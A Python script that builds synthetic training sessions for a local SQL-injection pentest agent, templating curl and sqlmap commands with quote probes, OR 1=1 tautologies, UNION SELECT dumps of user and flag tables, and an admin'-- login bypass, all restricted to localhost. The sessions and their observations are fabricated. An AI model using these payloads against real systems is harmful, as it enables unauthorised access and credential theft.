"""
generate_sqli_data.py
----------------------
Builds a focused SQL-injection training set for the local pentest agent.

Every generated session:
  - targets ONLY localhost (127.0.0.1 / localhost),
  - uses SINGLE, shell-free commands (no pipes, no redirects, no grep),
  - URL-encodes payloads,
  - uses SQLite-style errors the analyzer detects and CTF{...} flags,
  - ends with 'Command: done'.

Output: JSONL, one {"messages": [...]} per line, same shape as the existing data.
"""

import json
import random
import sys
import urllib.parse

random.seed(1234)

SYSTEM_PROMPT = (
    "You are an autonomous penetration testing agent. For each step, reason then "
    "act, using this exact format:\n\n"
    "Thought: <your reasoning about what to do next>\n"
    "Command: <a single shell command to execute>\n\n"
    "After running the command, you will receive an Observation. Use it to inform "
    "your next Thought and Command. When the objective is achieved, output:\n"
    "Thought: <brief summary of how the objective was met>\n"
    "Command: done"
)

HOSTS = ["127.0.0.1", "127.0.0.1", "localhost"]
PORTS = [5000, 5000, 8000, 8080, 5001, 3000, 8888, 80]
SEARCH_PATHS = ["/search", "/search", "/products", "/items", "/find", "/catalog/search"]
SEARCH_PARAMS = ["q", "q", "search", "name", "term", "query"]
ID_PATHS = ["/product", "/item", "/products/view", "/details", "/view"]
ID_PARAMS = ["id", "id", "pid", "product_id"]
LOGIN_PATHS = ["/login", "/login", "/signin", "/auth", "/admin/login"]

USER_TABLES = ["users", "users", "accounts", "members", "app_users", "customers"]
FLAG_TABLES = ["flags", "secret", "secrets", "ctf", "hidden"]
USERNAMES = ["admin", "administrator", "root", "superuser", "webadmin"]
PASSWORDS = ["P@ssw0rd!", "admin123", "letmein", "s3cr3t", "changeme2024", "hunter2"]

PRODUCTS = ["Laptop", "Keyboard", "Mouse", "Monitor", "Webcam", "Headset",
            "Phone", "Tablet", "Charger", "Speaker", "Router", "Camera"]


def flag():
    import string
    body = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(random.randint(8, 14)))
    pre = random.choice(["CTF", "CTF", "CTF"])  # analyzer only matches CTF{...}
    return pre + "{" + random.choice(["sql1_", "sqli_", "pwn_", "db_", "flag_"]) + body + "}"


def enc(payload):
    """URL-encode a payload the way it would go into a query string."""
    return urllib.parse.quote(payload, safe="")


def url(base, path, param=None, payload=None):
    if param is None:
        return f"{base}{path}"
    return f"{base}{path}?{param}={enc(payload)}"


def pick(*options):
    return random.choice(options)


# ---- paraphrase pools -------------------------------------------------------
TH_LOOK = [
    "First, fetch the home page to see how the site is structured.",
    "Start by loading the main page to understand the application.",
    "Begin with a simple request to the site to see what it returns.",
    "Look at the landing page before testing any inputs.",
]
TH_BASELINE = [
    "Do a normal search first, to see how a valid query behaves.",
    "Send a legitimate search term to learn the normal response.",
    "Establish a baseline with an ordinary, harmless search.",
    "Search for a real product so I know what a normal result looks like.",
]
TH_QUOTE = [
    "Add a single quote to the input to see if it breaks the SQL query.",
    "Inject a single quote; if the query is unsafe it will throw a database error.",
    "Test for injection by sending one single quote and watching for an error.",
    "Probe the parameter with a lone single quote to trigger a SQL error.",
]
TH_ORTRUE = [
    "Use an always-true condition to change the query's logic.",
    "Inject OR '1'='1 so the WHERE clause is always true.",
    "Send a tautology (OR 1=1) to make the query return everything.",
    "Force the condition true with OR '1'='1 to confirm control of the query.",
]
TH_ORDER = [
    "Find how many columns the query returns using ORDER BY.",
    "Determine the column count with ORDER BY before building a UNION.",
    "Count the columns via ORDER BY so the UNION will line up.",
    "Probe the number of output columns using ORDER BY n.",
]
TH_UNION_USERS = [
    "Use a UNION SELECT to read the users table through the search box.",
    "Pull usernames and passwords from the users table with a UNION query.",
    "Append a UNION SELECT to dump the credentials table.",
    "Extract the user accounts by unioning in the users table.",
]
TH_UNION_FLAG = [
    "Use a UNION SELECT to read the hidden flag from the database.",
    "Pull the secret flag out through a UNION query.",
    "Append a UNION SELECT targeting the flag table to steal the flag.",
    "Extract the flag by unioning in the secret table.",
]
TH_LOGIN_VIEW = [
    "Open the login page to see the form fields.",
    "Load the login form to learn the field names.",
    "Inspect the sign-in page before attempting a bypass.",
]
TH_LOGIN_BYPASS = [
    "Bypass authentication by commenting out the password check.",
    "Log in as admin using a classic ' -- authentication bypass.",
    "Inject admin'-- into the username to skip the password check.",
    "Attempt an auth bypass with a username of admin' --.",
]
TH_BLIND_TRUE = [
    "Confirm injection blindly: a true condition should return the normal results.",
    "Send AND '1'='1 and expect the usual results (true branch).",
]
TH_BLIND_FALSE = [
    "Now send a false condition; if results disappear, the input is injectable.",
    "Send AND '1'='2 and expect zero results (false branch).",
]
TH_SQLMAP = [
    "Automate the extraction with sqlmap against the confirmed parameter.",
    "Use sqlmap to dump the database now that injection is confirmed.",
    "Run sqlmap to enumerate and dump the data automatically.",
]
TH_FIX_PATH = [
    "That path returned 404; correct it to the real search endpoint.",
    "Wrong endpoint. Use the correct search path instead.",
]
TH_FIX_QUOTE = [
    "My quoting was off and the query was malformed; resend it cleanly.",
    "The payload did not inject; fix the encoding and try once more.",
]
DONE_TH = [
    "The injection is confirmed and the secret data was extracted. Objective met.",
    "Successfully confirmed SQL injection and retrieved the flag. Done.",
    "The database leaked its data through the injection; the goal is achieved.",
    "Credentials and the flag were extracted via SQL injection. Finished.",
]


def sqlite_error():
    # Errors consistent with sending a stray single quote into a LIKE '%...%' query.
    return pick(
        'Database error: unrecognized token: "\'%"',
        'Database error: near "\'": syntax error',
        "Database error: unrecognized token near the single quote",
        "sqlite3.OperationalError: unterminated string literal",
        'sqlite3.OperationalError: near "%\'": syntax error',
    )


def mysql_error():
    return pick(
        "You have an error in your SQL syntax; check the manual that corresponds to "
        "your MySQL server version for the right syntax to use near \"'\"",
        "Warning: mysqli_query(): You have an error in your SQL syntax near \"'\"",
    )


def a(content):
    return {"role": "assistant", "content": content}


def u(content):
    return {"role": "user", "content": content}


def step(thought, command):
    return a(f"Thought: {thought}\nCommand: {command}")


def obs(text):
    return u(f"Observation: {text}")


# ---- scenario builders ------------------------------------------------------

def scn_error_union_search(base, host):
    path = pick(*SEARCH_PATHS)
    param = pick(*SEARCH_PARAMS)
    utable = pick(*USER_TABLES)
    is_sqlite = random.random() < 0.7
    err = sqlite_error() if is_sqlite else mysql_error()
    ncols = random.choice([3, 4, 4])
    uname, pw = pick(*USERNAMES), pick(*PASSWORDS)
    f = flag()
    cols = ["id", "username", "password", "role"][:ncols]

    goal = (
        f"Find and confirm a SQL injection in the web application at {base}. "
        f"The product search page is {path} with a parameter named '{param}'. "
        f"Confirm the weakness and extract any hidden credentials or flag. "
        f"Black-box test, localhost only."
    )
    msgs = [{"role": "system", "content": SYSTEM_PROMPT}, u("Goal: " + goal)]

    steps = []
    if random.random() < 0.6:
        steps.append((pick(*TH_LOOK), f'curl -s {base}/'))
        steps.append(("__obs__", "HTML of the shop home page returned. It lists products and links to a search page. No obvious secrets in the page source."))
    prod = pick(*PRODUCTS)
    steps.append((pick(*TH_BASELINE), f'curl -s "{url(base, path, param, prod)}"'))
    steps.append(("__obs__", f'{random.randint(1,3)} result(s) for "{prod}". Normal product cards returned.'))

    steps.append((pick(*TH_QUOTE), f'curl -s "{url(base, path, param, chr(39))}"'))
    steps.append(("__obs__", err))

    steps.append((pick(*TH_ORTRUE), f'curl -s "{url(base, path, param, chr(39) + " OR " + chr(39) + "1" + chr(39) + "=" + chr(39) + "1")}"'))
    steps.append(("__obs__", f"{random.randint(8,40)} result(s) returned - the whole product table came back, confirming the OR 1=1 tautology works."))

    if random.random() < 0.7:
        steps.append((pick(*TH_ORDER), f'curl -s "{url(base, path, param, chr(39) + " ORDER BY " + str(ncols+1) + "-- -")}"'))
        steps.append(("__obs__", f'Database error: {pick("no such column", "Unknown column")} {ncols+1} in "order clause". So the query returns {ncols} columns.'))

    union_cols = ",".join(cols)
    steps.append((pick(*TH_UNION_USERS),
                  f'curl -s "{url(base, path, param, chr(39) + " UNION SELECT " + union_cols + " FROM " + utable + "-- -")}"'))
    steps.append(("__obs__", f"Results include a row: {uname} / {pw} (role: admin). The {utable} table was dumped through the search box."))

    ftable = pick(*FLAG_TABLES)
    fcols = ",".join(["flag" if i == 1 else "id" if i == 0 else "'x'" for i in range(ncols)])
    steps.append((pick(*TH_UNION_FLAG),
                  f'curl -s "{url(base, path, param, chr(39) + " UNION SELECT " + fcols + " FROM " + ftable + "-- -")}"'))
    steps.append(("__obs__", f"The page now shows the hidden value: {f}"))

    _emit(msgs, steps)
    msgs.append(step(pick(*DONE_TH), "done"))
    return msgs


def scn_login_bypass(base, host):
    path = pick(*LOGIN_PATHS)
    uname = pick(*USERNAMES)
    is_sqlite = random.random() < 0.7
    err = sqlite_error() if is_sqlite else mysql_error()
    goal = (
        f"Test the login form at {base}{path} for an authentication-bypass SQL "
        f"injection and gain an admin session. Localhost only, black-box."
    )
    msgs = [{"role": "system", "content": SYSTEM_PROMPT}, u("Goal: " + goal)]
    steps = []
    if random.random() < 0.5:
        steps.append((pick(*TH_LOGIN_VIEW), f'curl -s {base}{path}'))
        steps.append(("__obs__", "Login form returned with fields 'username' and 'password' (POST)."))
    if random.random() < 0.4:
        steps.append((pick(*TH_QUOTE),
                      f'curl -s -X POST --data "username={enc(chr(39))}&password=x" "{base}{path}"'))
        steps.append(("__obs__", err))
    steps.append((pick(*TH_LOGIN_BYPASS),
                  f'curl -s -X POST --data "username={enc(uname + chr(39) + "-- -")}&password=x" "{base}{path}"'))
    steps.append(("__obs__", f"Logged in as {uname} (role: admin). The password check was bypassed with the SQL comment."))
    _emit(msgs, steps)
    msgs.append(step(pick(*DONE_TH), "done"))
    return msgs


def scn_numeric_id(base, host):
    path = pick(*ID_PATHS)
    param = pick(*ID_PARAMS)
    utable = pick(*USER_TABLES)
    err = sqlite_error()
    f = flag()
    goal = (
        f"Assess {base}{path} (parameter '{param}') for SQL injection. It takes a "
        f"numeric id. Confirm injection and extract the hidden flag. Localhost only."
    )
    msgs = [{"role": "system", "content": SYSTEM_PROMPT}, u("Goal: " + goal)]
    steps = [
        (pick(*TH_BASELINE), f'curl -s "{base}{path}?{param}=1"'),
        ("__obs__", "One product returned for id=1. Normal response."),
        (pick(*TH_QUOTE), f'curl -s "{base}{path}?{param}={enc("1" + chr(39))}"'),
        ("__obs__", err),
        (pick(*TH_ORTRUE), f'curl -s "{base}{path}?{param}={enc("1 OR 1=1")}"'),
        ("__obs__", f"{random.randint(5,30)} products returned - OR 1=1 works, the id parameter is injectable."),
        (pick(*TH_UNION_FLAG),
         f'curl -s "{base}{path}?{param}={enc("1 UNION SELECT flag,2,3,4 FROM " + pick(*FLAG_TABLES) + "-- -")}"'),
        ("__obs__", f"The response contains the secret: {f}"),
    ]
    _emit(msgs, steps)
    msgs.append(step(pick(*DONE_TH), "done"))
    return msgs


def scn_blind(base, host):
    path = pick(*SEARCH_PATHS)
    param = pick(*SEARCH_PARAMS)
    prod = pick(*PRODUCTS)
    goal = (
        f"The parameter '{param}' at {base}{path} may be blind-injectable (no error "
        f"shown). Confirm it using boolean conditions. Localhost only, black-box."
    )
    msgs = [{"role": "system", "content": SYSTEM_PROMPT}, u("Goal: " + goal)]
    steps = [
        (pick(*TH_BASELINE), f'curl -s "{url(base, path, param, prod)}"'),
        ("__obs__", f'1 result for "{prod}".'),
        (pick(*TH_BLIND_TRUE), f'curl -s "{url(base, path, param, prod + chr(39) + " AND " + chr(39) + "1" + chr(39) + "=" + chr(39) + "1")}"'),
        ("__obs__", f'1 result for "{prod}" - same as normal (true branch).'),
        (pick(*TH_BLIND_FALSE), f'curl -s "{url(base, path, param, prod + chr(39) + " AND " + chr(39) + "1" + chr(39) + "=" + chr(39) + "2")}"'),
        ("__obs__", "0 results - the page changed with the condition, confirming blind SQL injection."),
    ]
    _emit(msgs, steps)
    msgs.append(step("Blind SQL injection confirmed via the true/false difference in results.", "done"))
    return msgs


def scn_sqlmap(base, host):
    path = pick(*SEARCH_PATHS)
    param = pick(*SEARCH_PARAMS)
    err = sqlite_error()
    f = flag()
    utable = pick(*USER_TABLES)
    goal = (
        f"Confirm and exploit SQL injection in '{param}' at {base}{path}. You may use "
        f"sqlmap to automate extraction. Localhost only."
    )
    msgs = [{"role": "system", "content": SYSTEM_PROMPT}, u("Goal: " + goal)]
    steps = [
        (pick(*TH_QUOTE), f'curl -s "{url(base, path, param, chr(39))}"'),
        ("__obs__", err),
        (pick(*TH_SQLMAP), f'sqlmap -u "{base}{path}?{param}=1" --batch --dbms sqlite --dump'),
        ("__obs__", f"sqlmap confirmed the '{param}' parameter is injectable and dumped table '{utable}'. One row holds the value {f}."),
    ]
    _emit(msgs, steps)
    msgs.append(step(pick(*DONE_TH), "done"))
    return msgs


def scn_recovery(base, host):
    """Teaches recovering from a mistake (wrong path / bad quoting), then succeeding."""
    good_path = pick(*SEARCH_PATHS)
    param = pick(*SEARCH_PARAMS)
    err = sqlite_error()
    f = flag()
    ftable = pick(*FLAG_TABLES)
    goal = (
        f"Find a SQL injection at {base} and capture the flag. The searchable page is "
        f"{good_path} (parameter '{param}'). Localhost only, black-box."
    )
    msgs = [{"role": "system", "content": SYSTEM_PROMPT}, u("Goal: " + goal)]
    steps = []
    if random.random() < 0.5:
        wrong = pick("/product/2", "/items/list", "/shop", "/catalog")
        steps.append(("Explore a likely page to understand the app.", f'curl -s "{base}{wrong}"'))
        steps.append(("__obs__", "HTTP/1.1 404 NOT FOUND - that page does not exist."))
        steps.append((pick(*TH_FIX_PATH), f'curl -s "{url(base, good_path, param, pick(*PRODUCTS))}"'))
        steps.append(("__obs__", "Product results returned - this is the correct search endpoint."))
    else:
        steps.append(("Probe the search parameter for injection.", f'curl -s "{base}{good_path}?{param}={chr(39)}'))
        steps.append(("__obs__", "[refused: the command could not be parsed (likely an unbalanced quote) - rewrite it as one clean command]"))
        steps.append((pick(*TH_FIX_QUOTE), f'curl -s "{url(base, good_path, param, chr(39))}"'))
        steps.append(("__obs__", err))
    steps.append((pick(*TH_UNION_FLAG),
                  f'curl -s "{url(base, good_path, param, chr(39) + " UNION SELECT id,flag,flag,id FROM " + ftable + "-- -")}"'))
    steps.append(("__obs__", f"The hidden flag is revealed: {f}"))
    _emit(msgs, steps)
    msgs.append(step(pick(*DONE_TH), "done"))
    return msgs


def _emit(msgs, steps):
    """steps is a list of (thought, command) and ('__obs__', text) pairs in order."""
    for kind, payload in steps:
        if kind == "__obs__":
            msgs.append(obs(payload))
        else:
            msgs.append(step(kind, payload))


SCENARIOS = (
    [scn_error_union_search] * 10 +
    [scn_login_bypass] * 4 +
    [scn_numeric_id] * 4 +
    [scn_blind] * 3 +
    [scn_sqlmap] * 2 +
    [scn_recovery] * 4
)


def validate(msgs):
    """Reject any session that violates our hard rules (safety / shell-free)."""
    assert msgs[0]["role"] == "system"
    assert msgs[1]["role"] == "user" and msgs[1]["content"].startswith("Goal:")
    saw_done = False
    for m in msgs:
        assert m["role"] in ("system", "user", "assistant")
        if m["role"] == "assistant":
            assert "Thought:" in m["content"] and "Command:" in m["content"]
            cmd = m["content"].split("Command:", 1)[1].strip().splitlines()[0]
            if cmd == "done":
                saw_done = True
                continue
            # hard rules
            assert "|" not in cmd, f"pipe in command: {cmd}"
            assert ">" not in cmd and "`" not in cmd and "$(" not in cmd, f"shell meta: {cmd}"
            assert ";" not in cmd and "&&" not in cmd, f"chaining: {cmd}"
            prog = cmd.split()[0]
            assert prog in ("curl", "sqlmap", "wget"), f"unexpected program: {prog}"
            assert ("127.0.0.1" in cmd) or ("localhost" in cmd), f"non-local: {cmd}"
    assert saw_done, "session did not end with done"
    assert msgs[-1]["role"] == "assistant", "session must end on an assistant turn"
    return True


def main():
    n = int(sys.argv[1]) if len(sys.argv) > 1 else 2000
    out = sys.argv[2] if len(sys.argv) > 2 else "sqli_sessions.jsonl"
    rows, kinds = [], {}
    tries = 0
    while len(rows) < n and tries < n * 5:
        tries += 1
        fn = random.choice(SCENARIOS)
        host = pick(*HOSTS)
        base = f"http://{host}:{pick(*PORTS)}" if random.random() < 0.9 else f"http://{host}"
        try:
            msgs = fn(base, host)
            validate(msgs)
        except AssertionError as e:
            # skip any malformed session rather than ship a bad example
            continue
        rows.append({"messages": msgs})
        kinds[fn.__name__] = kinds.get(fn.__name__, 0) + 1

    with open(out, "w", encoding="utf-8") as f:
        for r in rows:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")

    print(f"wrote {len(rows)} sessions to {out}")
    for k, v in sorted(kinds.items()):
        print(f"  {k}: {v}")


if __name__ == "__main__":
    main()
